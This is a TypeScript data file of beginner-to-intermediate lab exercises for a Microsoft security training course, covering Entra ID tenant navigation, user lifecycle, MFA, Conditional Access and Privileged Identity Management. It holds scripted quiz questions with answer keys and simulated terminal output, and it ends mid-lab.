// ================================================================
// SHADOWXLAB - Microsoft Security Lab Definitions
// Labs for modules 201-220 covering Entra ID, Defender, Sentinel, Purview
// ================================================================

import { LabDefinition } from './LabEngine';

// ============================================================================
// STAGE 1: IDENTITY FUNDAMENTALS (Modules 201-204)
// ============================================================================

export const module201Labs: LabDefinition[] = [
  {
    id: 'lab-m201-entra-tenant-tour',
    title: 'Entra ID Tenant Tour',
    description: 'Navigate the Entra Admin Center and understand tenant architecture, user management, and identity services.',
    moduleId: 201,
    difficulty: 'beginner',
    duration: 25,
    objectives: [
      'Navigate Entra Admin Center confidently',
      'Understand tenant structure and services',
      'Identify key identity management areas',
      'View user and group configurations'
    ],
    prerequisites: [],
    passingScore: 70,
    tags: ['entra', 'identity', 'fundamentals', 'sc-900', 'sc-300'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Identity is the New Perimeter',
        instruction: 'In Zero Trust, identity replaces the network as the security perimeter. Every access request is verified based on WHO is asking, not WHERE they are. Microsoft Entra ID is the control plane for all identity decisions.',
        learningOutcome: 'Understand why identity is central to modern security',
        terminalOutput: [
          '[ENTRA] Microsoft Entra ID - Enterprise Identity Platform',
          '[ENTRA] Tenant: contoso.onmicrosoft.com',
          '[ENTRA] Users: 2,500 | Groups: 450 | Apps: 180',
          '[ENTRA] License: Entra ID P2 (Premium)',
          '[ENTRA] Status: Zero Trust Enabled'
        ]
      },
      {
        id: 1,
        phase: 'concept',
        title: 'Tenant Architecture',
        instruction: 'A tenant is your organization\'s dedicated instance of Entra ID. It contains:\n\n• Users and Groups\n• Registered Applications\n• Device Identities\n• Authentication Policies\n• Conditional Access Rules\n\nEvery Microsoft 365 service relies on this tenant for identity.',
        learningOutcome: 'Understand what a tenant contains',
        terminalOutput: [
          '[TENANT] Directory Objects Overview:',
          '[TENANT] ├── Users: 2,500 (2,100 members, 400 guests)',
          '[TENANT] ├── Groups: 450 (300 security, 150 M365)',
          '[TENANT] ├── Devices: 3,200 registered',
          '[TENANT] ├── Applications: 180 registered',
          '[TENANT] └── Service Principals: 250'
        ]
      },
      {
        id: 2,
        phase: 'tool_intro',
        title: 'Entra Admin Center',
        instruction: 'The Entra Admin Center (entra.microsoft.com) is your primary interface for identity management. Key areas:\n\n• Identity → Users, Groups, Roles\n• Protection → Conditional Access, MFA, Risk\n• Applications → Enterprise apps, App registrations\n• Governance → Access reviews, Lifecycle\n• Monitoring → Sign-in logs, Audit logs',
        learningOutcome: 'Know the Entra Admin Center layout',
        terminalOutput: [
          '[ADMIN CENTER] Navigation Structure:',
          '[ADMIN CENTER] Identity ──────────────────',
          '[ADMIN CENTER]   Users | Groups | External Identities | Roles',
          '[ADMIN CENTER] Protection ────────────────',
          '[ADMIN CENTER]   Conditional Access | MFA | Identity Protection',
          '[ADMIN CENTER] Monitoring ─────────────────',
          '[ADMIN CENTER]   Sign-in logs | Audit logs | Workbooks'
        ]
      },
      {
        id: 3,
        phase: 'guided',
        title: 'Locate User Management',
        instruction: 'A new employee needs to be created in the directory. Where in Entra Admin Center do you navigate to create a new user?',
        validation: {
          type: 'select',
          options: [
            { id: 'identity-users', label: 'Identity → Users → All users → New user', isCorrect: true },
            { id: 'applications', label: 'Applications → Enterprise applications', isCorrect: false },
            { id: 'protection', label: 'Protection → Conditional Access', isCorrect: false },
            { id: 'governance', label: 'Governance → Access reviews', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! User management is under Identity → Users.',
            incorrect: 'User creation is under Identity → Users → All users → New user.'
          }
        },
        learningOutcome: 'Navigate to user management'
      },
      {
        id: 4,
        phase: 'guided',
        title: 'Identify License Status',
        instruction: 'The security team asks if you have Conditional Access available. Which Entra ID license tier includes Conditional Access?\n\n• Entra ID Free\n• Entra ID P1\n• Entra ID P2',
        validation: {
          type: 'select',
          options: [
            { id: 'p1', label: 'Entra ID P1 (or higher)', isCorrect: true },
            { id: 'free', label: 'Entra ID Free', isCorrect: false },
            { id: 'p2-only', label: 'Only Entra ID P2', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Conditional Access requires P1 or higher.',
            incorrect: 'Conditional Access is a P1 feature, included in P1 and P2.'
          }
        },
        learningOutcome: 'Understand licensing requirements'
      },
      {
        id: 5,
        phase: 'hands_on',
        title: 'Review User Properties',
        instruction: 'You are reviewing user "alex.johnson@contoso.com". The account shows:\n\n• Account enabled: Yes\n• MFA status: Not registered\n• Last sign-in: 45 days ago\n• Assigned licenses: Microsoft 365 E5\n\nWhat is the primary security concern?',
        validation: {
          type: 'select',
          options: [
            { id: 'mfa', label: 'No MFA registered - account vulnerable to credential theft', isCorrect: true },
            { id: 'inactive', label: 'Inactive for 45 days - possible stale account', isCorrect: false },
            { id: 'license', label: 'E5 license might be over-provisioned', isCorrect: false },
            { id: 'none', label: 'No concerns - account looks normal', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! MFA is the top priority. Without it, a phished password = account takeover.',
            incorrect: 'While inactivity is a concern, no MFA is a critical security gap.'
          }
        },
        learningOutcome: 'Identify security gaps in user accounts',
        consequence: {
          correct: { message: 'Security gap identified correctly', terminalOutput: ['[SECURITY] MFA enrollment required for alex.johnson@contoso.com'] },
          incorrect: { message: 'Missed critical MFA gap', riskScoreChange: 5 }
        }
      },
      {
        id: 6,
        phase: 'hands_on',
        title: 'Analyze Group Membership',
        instruction: 'User "sarah.manager@contoso.com" is member of:\n\n• All Employees (dynamic)\n• Finance Department\n• Global Administrators (!)\n• VPN Users\n\nWhat action is required?',
        validation: {
          type: 'select',
          options: [
            { id: 'remove-ga', label: 'Remove from Global Administrators - violates least privilege', isCorrect: true },
            { id: 'remove-vpn', label: 'Remove from VPN Users - remote access risk', isCorrect: false },
            { id: 'verify-dynamic', label: 'Verify dynamic group rules', isCorrect: false },
            { id: 'no-action', label: 'No action needed', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Global Admin for a manager violates least privilege. This needs immediate review.',
            incorrect: 'Global Administrator membership is the critical issue - excessive privilege.'
          }
        },
        learningOutcome: 'Apply least privilege to group memberships'
      },
      {
        id: 7,
        phase: 'interpret',
        title: 'Sign-in Log Analysis',
        instruction: 'Review the sign-in logs for the past 24 hours:\n\n• Successful sign-ins: 2,450\n• Failed sign-ins: 180\n• MFA prompted: 2,200\n• Conditional Access blocked: 45\n• Risky sign-ins: 12\n\nWhat metric indicates good security posture?',
        validation: {
          type: 'select',
          options: [
            { id: 'mfa-rate', label: 'High MFA prompt rate (90%) shows MFA is enforced broadly', isCorrect: true },
            { id: 'blocked', label: 'CA blocked 45 - policies are working', isCorrect: false },
            { id: 'risky', label: 'Only 12 risky - low threat activity', isCorrect: false },
            { id: 'success', label: 'High success rate - users can access resources', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! 90% MFA prompt rate indicates broad MFA enforcement, your best protection.',
            incorrect: 'MFA coverage is the key security indicator. 90% is strong.'
          }
        },
        learningOutcome: 'Interpret sign-in metrics for security posture'
      },
      {
        id: 8,
        phase: 'takeaway',
        title: 'Lab Complete - Entra ID Fundamentals',
        instruction: 'You now understand the foundation of Microsoft identity.\n\nKEY LESSONS:\n✓ Entra ID is the identity control plane for Zero Trust\n✓ Tenants contain users, groups, apps, and policies\n✓ Entra Admin Center is your primary management interface\n✓ MFA enrollment is a critical security baseline\n✓ Sign-in logs reveal your security posture',
        learningOutcome: 'Mastered Entra ID fundamentals',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Entra ID Tenant Tour',
          '[LAB] =============================================',
          '[LAB] You navigated the Entra Admin Center',
          '[LAB] You identified user security gaps',
          '[LAB] You analyzed identity metrics',
          '[LAB] =============================================',
          '[LAB] Achievement Unlocked: Identity Explorer 🔐'
        ]
      }
    ]
  },
  {
    id: 'lab-m201-user-lifecycle',
    title: 'User Lifecycle Management',
    description: 'Manage the complete user lifecycle from creation through departure, including provisioning, updates, and deprovisioning.',
    moduleId: 201,
    difficulty: 'beginner',
    duration: 30,
    objectives: [
      'Create and configure user accounts',
      'Assign licenses and group memberships',
      'Update user properties',
      'Properly deprovision departing users'
    ],
    prerequisites: ['lab-m201-entra-tenant-tour'],
    passingScore: 70,
    tags: ['entra', 'user-management', 'lifecycle', 'sc-300'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Identity Lifecycle',
        instruction: 'Every identity has a lifecycle:\n\n1. JOINER - New employee arrives, needs access\n2. MOVER - Employee changes role, access changes\n3. LEAVER - Employee departs, access must be revoked\n\nSecurity depends on timely execution at each stage. Stale access is a major risk.',
        learningOutcome: 'Understand identity lifecycle stages',
        terminalOutput: [
          '[LIFECYCLE] Identity Lifecycle Stages:',
          '[LIFECYCLE] JOINER → Create account, assign access',
          '[LIFECYCLE] MOVER  → Update access for new role',
          '[LIFECYCLE] LEAVER → Revoke all access immediately'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'User Creation Options',
        instruction: 'Entra ID offers multiple ways to create users:\n\n• Manual creation in Admin Center\n• Bulk import via CSV\n• PowerShell/Graph API automation\n• Directory sync from on-premises AD\n• HR-driven provisioning (Workday, SAP)\n\nEnterprise typically uses sync or HR-driven for employees.',
        learningOutcome: 'Know user provisioning methods',
        terminalOutput: [
          '[PROVISIONING] User Creation Methods:',
          '[PROVISIONING] Manual: Admin Center (small scale)',
          '[PROVISIONING] Bulk: CSV import (migration)',
          '[PROVISIONING] Automated: Graph API / PowerShell',
          '[PROVISIONING] Sync: Azure AD Connect (hybrid)',
          '[PROVISIONING] HR: Workday, SAP SuccessFactors'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'New Employee Onboarding',
        instruction: 'HR notifies you: New employee "Priya Sharma" joining Finance tomorrow.\n\nRequired:\n• Email: priya.sharma@contoso.com\n• Department: Finance\n• Manager: finance.manager@contoso.com\n• Access: Microsoft 365, Finance apps\n\nWhat is the FIRST step?',
        validation: {
          type: 'select',
          options: [
            { id: 'create-user', label: 'Create user account with proper attributes', isCorrect: true },
            { id: 'assign-license', label: 'Assign Microsoft 365 license', isCorrect: false },
            { id: 'add-groups', label: 'Add to Finance security groups', isCorrect: false },
            { id: 'notify-manager', label: 'Notify manager of access', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Account creation is always first. License and group assignment follows.',
            incorrect: 'The account must exist before you can assign anything to it.'
          }
        },
        learningOutcome: 'Follow proper onboarding sequence'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Configure User Properties',
        instruction: 'Creating user Priya Sharma. Which properties are REQUIRED for proper provisioning?\n\nSelect all that apply:\n• Display name\n• User principal name (email)\n• Password (temporary)\n• Job title\n• Manager\n• Photo',
        validation: {
          type: 'select',
          options: [
            { id: 'required', label: 'Display name, UPN, and Password are required; Job title and Manager are recommended', isCorrect: true },
            { id: 'all', label: 'All properties are required', isCorrect: false },
            { id: 'only-upn', label: 'Only UPN is required', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Display name, UPN, and password are required. Job title and manager are important for access decisions but not required.',
            incorrect: 'Display name, UPN, and password are required. Others are recommended but optional.'
          }
        },
        learningOutcome: 'Know required vs optional user properties'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'License Assignment',
        instruction: 'User created. Now assign licenses. Priya needs:\n\n• Email and calendar\n• Document collaboration\n• Video meetings\n\nWhich license covers these needs?',
        validation: {
          type: 'select',
          options: [
            { id: 'm365-e3', label: 'Microsoft 365 E3 - Includes Exchange, SharePoint, Teams', isCorrect: true },
            { id: 'exchange-only', label: 'Exchange Online Plan 1 - Email only', isCorrect: false },
            { id: 'm365-f3', label: 'Microsoft 365 F3 - Frontline worker, limited features', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! M365 E3 provides full productivity suite including email, SharePoint, and Teams.',
            incorrect: 'M365 E3 covers all productivity needs. Single-service licenses are for specific scenarios.'
          }
        },
        learningOutcome: 'Match licenses to user needs'
      },
      {
        id: 5,
        phase: 'hands_on',
        title: 'Departure - Immediate Actions',
        instruction: 'HR alert: Employee "john.doe@contoso.com" departed unexpectedly. He had access to:\n\n• Financial systems\n• Customer data\n• Admin portal\n\nWhat is the IMMEDIATE first action?',
        validation: {
          type: 'select',
          options: [
            { id: 'block-signin', label: 'Block sign-in immediately to prevent access', isCorrect: true },
            { id: 'delete-account', label: 'Delete the account', isCorrect: false },
            { id: 'remove-licenses', label: 'Remove licenses first', isCorrect: false },
            { id: 'notify-manager', label: 'Notify manager and wait for approval', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Block sign-in immediately. This prevents any access while you complete the full offboarding process.',
            incorrect: 'BLOCK SIGN-IN is the immediate action. Delete comes later after data retention needs are met.'
          }
        },
        learningOutcome: 'Execute immediate offboarding security actions',
        consequence: {
          correct: { message: 'Access blocked immediately', terminalOutput: ['[SECURITY] User sign-in blocked: john.doe@contoso.com', '[SECURITY] Active sessions revoked'] },
          incorrect: { message: 'Delayed action - potential data exfiltration window', riskScoreChange: 15 }
        }
      },
      {
        id: 6,
        phase: 'interpret',
        title: 'Offboarding Checklist',
        instruction: 'After blocking sign-in, complete the offboarding checklist:\n\n1. ☐ Block sign-in (done)\n2. ☐ Revoke active sessions\n3. ☐ Reset password\n4. ☐ Remove from groups\n5. ☐ Remove licenses\n6. ☐ Set mailbox to shared (retain emails)\n7. ☐ Transfer OneDrive to manager\n8. ☐ Delete account (after retention period)\n\nWhy reset the password if sign-in is already blocked?',
        validation: {
          type: 'select',
          options: [
            { id: 'sessions', label: 'Existing sessions might still work until token expires', isCorrect: true },
            { id: 'habit', label: 'It\'s just standard procedure', isCorrect: false },
            { id: 'logs', label: 'For audit log documentation', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! OAuth tokens can remain valid. Password reset + session revocation ensures complete lockout.',
            incorrect: 'Active sessions use tokens that might not immediately honor the block. Reset ensures token invalidation.'
          }
        },
        learningOutcome: 'Understand complete offboarding security'
      },
      {
        id: 7,
        phase: 'takeaway',
        title: 'Lab Complete - User Lifecycle',
        instruction: 'You can now manage the complete identity lifecycle.\n\nKEY LESSONS:\n✓ Joiner-Mover-Leaver defines the identity lifecycle\n✓ Account creation requires: Display name, UPN, Password\n✓ License assignment enables service access\n✓ Block sign-in is the FIRST offboarding action\n✓ Complete offboarding prevents residual access',
        learningOutcome: 'Mastered user lifecycle management',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: User Lifecycle Management',
          '[LAB] =============================================',
          '[LAB] Achievement Unlocked: Identity Lifecycle Pro 👤'
        ]
      }
    ]
  }
];

export const module202Labs: LabDefinition[] = [
  {
    id: 'lab-m202-mfa-configuration',
    title: 'MFA Configuration and Enforcement',
    description: 'Configure multi-factor authentication methods and understand how MFA stops 99.9% of account compromise attacks.',
    moduleId: 202,
    difficulty: 'beginner',
    duration: 30,
    objectives: [
      'Configure MFA methods in Entra ID',
      'Understand authentication strength policies',
      'Test MFA enrollment and sign-in flow',
      'Block legacy authentication'
    ],
    prerequisites: [],
    passingScore: 70,
    tags: ['mfa', 'authentication', 'security', 'sc-300'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Why MFA Matters',
        instruction: 'Microsoft research shows:\n\n• 99.9% of account compromise attacks are stopped by MFA\n• Password spray, phishing, credential stuffing - all defeated\n• MFA is the single most effective security control\n\nIf you do ONE security thing, it should be MFA everywhere.',
        learningOutcome: 'Understand MFA effectiveness',
        terminalOutput: [
          '[SECURITY] Account Compromise Prevention:',
          '[SECURITY] Without MFA: Vulnerable to password attacks',
          '[SECURITY] With MFA: 99.9% of attacks blocked',
          '[SECURITY] MFA is your #1 identity protection'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Authentication Methods',
        instruction: 'Entra ID supports multiple MFA methods:\n\n• Microsoft Authenticator (push notification)\n• Authenticator TOTP codes\n• FIDO2 security keys (passwordless)\n• Windows Hello for Business\n• SMS/Voice (legacy, less secure)\n• Hardware tokens (OATH)\n\nAuthenticator app and FIDO2 are recommended.',
        learningOutcome: 'Know available MFA methods',
        terminalOutput: [
          '[MFA] Authentication Methods (Strongest → Weakest):',
          '[MFA] ★★★ FIDO2 Security Key (phish-resistant)',
          '[MFA] ★★★ Windows Hello (phish-resistant)',
          '[MFA] ★★☆ Authenticator App (push/TOTP)',
          '[MFA] ★☆☆ SMS/Voice (vulnerable to SIM swap)'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Enable MFA Methods',
        instruction: 'You are configuring authentication methods policy. The security team wants:\n\n• Push notifications for all users\n• FIDO2 keys for admins\n• Disable SMS (phishing risk)\n\nWhere do you configure this?',
        validation: {
          type: 'select',
          options: [
            { id: 'auth-methods', label: 'Protection → Authentication methods → Policies', isCorrect: true },
            { id: 'ca', label: 'Conditional Access policies', isCorrect: false },
            { id: 'user-settings', label: 'Individual user settings', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Authentication methods policies centrally control which methods are available.',
            incorrect: 'Authentication methods are configured under Protection → Authentication methods.'
          }
        },
        learningOutcome: 'Navigate to authentication methods configuration'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Configure Method Targets',
        instruction: 'Setting up Authenticator app policy:\n\n• Target: All users\n• Number matching: Required\n• Show additional context: Enabled\n\nWhy is number matching important?',
        validation: {
          type: 'select',
          options: [
            { id: 'fatigue', label: 'Prevents MFA fatigue attacks - user must verify the specific number shown', isCorrect: true },
            { id: 'usability', label: 'Just for better user experience', isCorrect: false },
            { id: 'compliance', label: 'Required for compliance', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! MFA fatigue attacks spam approve requests. Number matching requires reading and entering the specific code.',
            incorrect: 'Number matching defeats MFA fatigue attacks where attackers spam push notifications hoping user will approve.'
          }
        },
        learningOutcome: 'Configure MFA to resist fatigue attacks'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Block Legacy Authentication',
        instruction: 'Legacy protocols (IMAP, POP3, SMTP, older Exchange) don\'t support MFA. An attacker with stolen credentials can bypass MFA using legacy protocols.\n\nHow do you block legacy authentication?',
        validation: {
          type: 'select',
          options: [
            { id: 'ca-policy', label: 'Conditional Access policy blocking "Other clients"', isCorrect: true },
            { id: 'disable-protocols', label: 'Disable protocols in Exchange', isCorrect: false },
            { id: 'tenant-setting', label: 'Tenant-wide toggle', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! A Conditional Access policy targeting "Other clients" blocks legacy authentication.',
            incorrect: 'Conditional Access with "Other clients" condition is the recommended approach.'
          }
        },
        learningOutcome: 'Block legacy authentication to enforce MFA',
        consequence: {
          correct: { message: 'Legacy auth blocked', terminalOutput: ['[SECURITY] Legacy authentication blocked for all users', '[SECURITY] MFA bypass path eliminated'] },
          incorrect: { message: 'Legacy auth bypass still possible', riskScoreChange: 10 }
        }
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'MFA Registration Report',
        instruction: 'MFA registration status report shows:\n\n• Registered users: 2,300 (92%)\n• Unregistered users: 200 (8%)\n• Admin accounts registered: 28/30 (93%)\n\nWhich finding requires immediate action?',
        validation: {
          type: 'select',
          options: [
            { id: 'admin-gap', label: '2 admin accounts without MFA - critical risk', isCorrect: true },
            { id: 'user-gap', label: '200 users unregistered - needs follow-up', isCorrect: false },
            { id: 'good', label: '92% is good enough', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Admin accounts without MFA are critical. Those 2 admins need MFA immediately.',
            incorrect: 'Admin accounts are high-value targets. Any admin without MFA is an emergency.'
          }
        },
        learningOutcome: 'Prioritize MFA gaps by risk'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Lab Complete - MFA Configuration',
        instruction: 'MFA is now your first line of defense.\n\nKEY LESSONS:\n✓ MFA stops 99.9% of account compromises\n✓ Authenticator app and FIDO2 are recommended\n✓ Number matching prevents MFA fatigue attacks\n✓ Block legacy authentication to enforce MFA\n✓ Admin MFA is non-negotiable',
        learningOutcome: 'Mastered MFA configuration',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: MFA Configuration',
          '[LAB] =============================================',
          '[LAB] Achievement Unlocked: MFA Champion 🔒'
        ]
      }
    ]
  }
];

export const module203Labs: LabDefinition[] = [
  {
    id: 'lab-m203-conditional-access',
    title: 'Conditional Access Policy Design',
    description: 'Design and implement Conditional Access policies that enforce Zero Trust principles with context-aware access decisions.',
    moduleId: 203,
    difficulty: 'intermediate',
    duration: 40,
    objectives: [
      'Understand Conditional Access policy structure',
      'Create policies for common scenarios',
      'Use What-If tool for testing',
      'Troubleshoot access issues'
    ],
    prerequisites: ['lab-m202-mfa-configuration'],
    passingScore: 75,
    tags: ['conditional-access', 'zero-trust', 'policy', 'sc-300'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Zero Trust Policy Engine',
        instruction: 'Conditional Access is the Zero Trust decision engine:\n\n• Evaluates every sign-in in real-time\n• Considers: User, Device, Location, App, Risk\n• Makes allow/block/require decisions\n• Enforces controls: MFA, compliant device, terms of use\n\nNo more implicit trust based on network location.',
        learningOutcome: 'Understand Conditional Access role in Zero Trust',
        terminalOutput: [
          '[ZERO TRUST] Conditional Access Evaluation:',
          '[ZERO TRUST] Signal: User + Device + Location + App + Risk',
          '[ZERO TRUST] Decision: Allow | Block | Require controls',
          '[ZERO TRUST] Enforcement: MFA | Device compliance | Session limits'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Policy Components',
        instruction: 'Every CA policy has three parts:\n\n1. ASSIGNMENTS (When does it apply?)\n   • Users/groups (who)\n   • Cloud apps (what)\n   • Conditions (where, how)\n\n2. ACCESS CONTROLS (What to do?)\n   • Grant: Allow with controls\n   • Block: Deny access\n   • Session: Limit what can be done\n\n3. ENABLE (Is it active?)\n   • Report-only: Test mode\n   • On: Enforced',
        learningOutcome: 'Know CA policy structure',
        terminalOutput: [
          '[POLICY] Conditional Access Policy Structure:',
          '[POLICY] ┌─ ASSIGNMENTS ─────────────────────',
          '[POLICY] │  Users: Who is affected?',
          '[POLICY] │  Apps: Which applications?',
          '[POLICY] │  Conditions: When/where/how?',
          '[POLICY] ├─ ACCESS CONTROLS ─────────────────',
          '[POLICY] │  Grant: Block or require controls',
          '[POLICY] │  Session: Limit capabilities',
          '[POLICY] └─ ENABLE ──────────────────────────',
          '[POLICY]    Report-only | On'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Require MFA for Admins',
        instruction: 'Security requirement: All administrators must use MFA for every sign-in.\n\nDesign the policy:\n• Users: Directory roles = Global Admin, User Admin, etc.\n• Apps: All cloud apps\n• Grant: Require MFA\n\nWhat should you EXCLUDE to prevent lockout?',
        validation: {
          type: 'select',
          options: [
            { id: 'break-glass', label: 'Emergency access (break-glass) accounts', isCorrect: true },
            { id: 'service', label: 'Service accounts only', isCorrect: false },
            { id: 'nothing', label: 'Nothing - all admins should have MFA', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Break-glass accounts are emergency-only accounts excluded from CA. They have very long, complex passwords and are monitored.',
            incorrect: 'Always exclude break-glass accounts to prevent lockout scenarios.'
          }
        },
        learningOutcome: 'Design admin MFA policy with safety'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Block High-Risk Sign-ins',
        instruction: 'Identity Protection detects risky sign-ins (impossible travel, anonymous IP, malware-linked IP).\n\nCreate a policy that:\n• Applies when: Sign-in risk = High\n• Action: Block access\n• Applies to: All users (except break-glass)\n\nWhy block instead of just requiring MFA?',
        validation: {
          type: 'select',
          options: [
            { id: 'already-compromised', label: 'High risk often means credentials already compromised - even MFA might be bypassed', isCorrect: true },
            { id: 'convenience', label: 'Blocking is simpler for users', isCorrect: false },
            { id: 'compliance', label: 'Compliance requires blocking', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! High-risk sign-ins may involve session hijacking or MFA fatigue. Block first, investigate, then allow.',
            incorrect: 'High risk indicates possible compromise. Blocking prevents damage while you investigate.'
          }
        },
        learningOutcome: 'Use risk-based blocking appropriately',
        consequence: {
          correct: { message: 'High-risk sign-ins blocked', terminalOutput: ['[POLICY] High-risk sign-in policy enabled', '[POLICY] Blocks suspicious authentication attempts'] },
          incorrect: { message: 'Risk-based protection gap', riskScoreChange: 10 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'What-If Tool',
        instruction: 'Before enabling a policy, test with What-If:\n\nScenario:\n• User: ceo@contoso.com\n• App: Microsoft 365\n• Location: Foreign country\n• Device: Unmanaged\n\nYour policies require:\n• MFA for all users\n• Compliant device for M365\n• Block foreign locations for executives\n\nWhat will What-If show?',
        validation: {
          type: 'select',
          options: [
            { id: 'blocked', label: 'Blocked - Foreign location policy for executives applies', isCorrect: true },
            { id: 'mfa', label: 'Allowed with MFA required', isCorrect: false },
            { id: 'device', label: 'Blocked - Device not compliant', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Block policies take precedence. The geo-block for executives prevents access regardless of MFA.',
            incorrect: 'Block policies apply first. The executive geo-block policy will deny access.'
          }
        },
        learningOutcome: 'Use What-If to test policy outcomes'
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'Troubleshoot Access Failure',
        instruction: 'User reports: "I can\'t access SharePoint from my phone."\n\nSign-in log shows:\n• Result: Failure\n• Failure reason: Conditional Access\n• Policy: "Require compliant device for Microsoft 365"\n• Device: iOS, Not registered\n\nWhat\'s the fix?',
        validation: {
          type: 'select',
          options: [
            { id: 'enroll-device', label: 'User needs to enroll their device in Intune to become compliant', isCorrect: true },
            { id: 'exclude-user', label: 'Exclude the user from the policy', isCorrect: false },
            { id: 'disable-policy', label: 'Disable the policy', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! The policy is working as designed. User needs to enroll and make their device compliant.',
            incorrect: 'The policy is correct. Guide the user to enroll their device, don\'t weaken security.'
          }
        },
        learningOutcome: 'Troubleshoot CA using sign-in logs'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Lab Complete - Conditional Access',
        instruction: 'You can now design Zero Trust access policies.\n\nKEY LESSONS:\n✓ Conditional Access evaluates every sign-in\n✓ Policies have: Assignments, Controls, Enable state\n✓ Always exclude break-glass accounts\n✓ Block policies take precedence\n✓ What-If tool is essential before enabling\n✓ Sign-in logs explain access failures',
        learningOutcome: 'Mastered Conditional Access',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Conditional Access Policy Design',
          '[LAB] =============================================',
          '[LAB] Achievement Unlocked: Zero Trust Architect 🏗️'
        ]
      }
    ]
  }
];

export const module204Labs: LabDefinition[] = [
  {
    id: 'lab-m204-pim-jit-access',
    title: 'Privileged Identity Management - Just-in-Time Access',
    description: 'Implement PIM to eliminate standing admin access and require just-in-time elevation with approval workflows.',
    moduleId: 204,
    difficulty: 'intermediate',
    duration: 35,
    objectives: [
      'Understand privileged access risks',
      'Configure PIM for admin roles',
      'Execute just-in-time elevation workflow',
      'Conduct access reviews'
    ],
    prerequisites: ['lab-m203-conditional-access'],
    passingScore: 75,
    tags: ['pim', 'privileged-access', 'jit', 'sc-300', 'az-500'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'The Problem with Standing Access',
        instruction: 'Standing admin access = permanent target:\n\n• 80% of breaches involve privileged credentials\n• Admins don\'t need Global Admin 24/7\n• Compromised admin = total environment control\n• Attackers specifically hunt for admin accounts\n\nPIM provides "Just enough access, just in time."',
        learningOutcome: 'Understand standing access risks',
        terminalOutput: [
          '[RISK] Standing Admin Access Risks:',
          '[RISK] ✗ Always-on target for attackers',
          '[RISK] ✗ Credential theft = immediate escalation',
          '[RISK] ✗ No audit trail for privilege use',
          '[RISK] ✗ Violates least privilege principle'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'PIM Architecture',
        instruction: 'Privileged Identity Management (PIM) model:\n\n• ELIGIBLE: User CAN activate the role when needed\n• ACTIVE: User currently HAS the role (time-limited)\n\nWorkflow:\n1. Admin is ELIGIBLE for Global Admin\n2. Admin requests activation\n3. Approval workflow triggered\n4. Approved: Role becomes ACTIVE for 8 hours\n5. Automatic deactivation after expiry',
        learningOutcome: 'Understand PIM eligible vs active',
        terminalOutput: [
          '[PIM] Privileged Identity Management:',
          '[PIM] ELIGIBLE ──→ Request ──→ Approve ──→ ACTIVE',
          '[PIM]                                      │',
          '[PIM]                                      ↓',
          '[PIM]                                 Time-limited',
          '[PIM]                                      │',
          '[PIM]                                      ↓',
          '[PIM]                              Auto-deactivate'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Enable PIM for Global Admin',
        instruction: 'You\'re converting standing Global Admin access to PIM.\n\nCurrent state: 12 users with permanent Global Admin\nTarget state: All 12 become "eligible" with JIT activation\n\nWhat should the maximum activation duration be?',
        validation: {
          type: 'select',
          options: [
            { id: '8-hours', label: '8 hours - covers a work day, limits exposure', isCorrect: true },
            { id: '24-hours', label: '24 hours - convenient for admins', isCorrect: false },
            { id: '1-hour', label: '1 hour - maximum security', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! 8 hours is the recommended default - long enough for work, short enough to limit risk.',
            incorrect: '8 hours balances usability and security. Too short = frustration. Too long = unnecessary exposure.'
          }
        },
        learningOutcome: 'Set appropriate activation duration'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Configure Approval Workflow',
        instruction: 'For Global Admin activation, require approval.\n\nApproval settings:\n• Require approval: Yes\n• Approvers: Security team group\n• Require justification: Yes\n• Require MFA on activation: Yes\n\nWhy require justification?',
        validation: {
          type: 'select',
          options: [
            { id: 'audit', label: 'Creates audit trail - approver knows WHY access is needed', isCorrect: true },
            { id: 'compliance', label: 'Just for compliance checkbox', isCorrect: false },
            { id: 'delay', label: 'Adds friction to slow down attackers', isCorrect: false }
          ],
          feedback: {
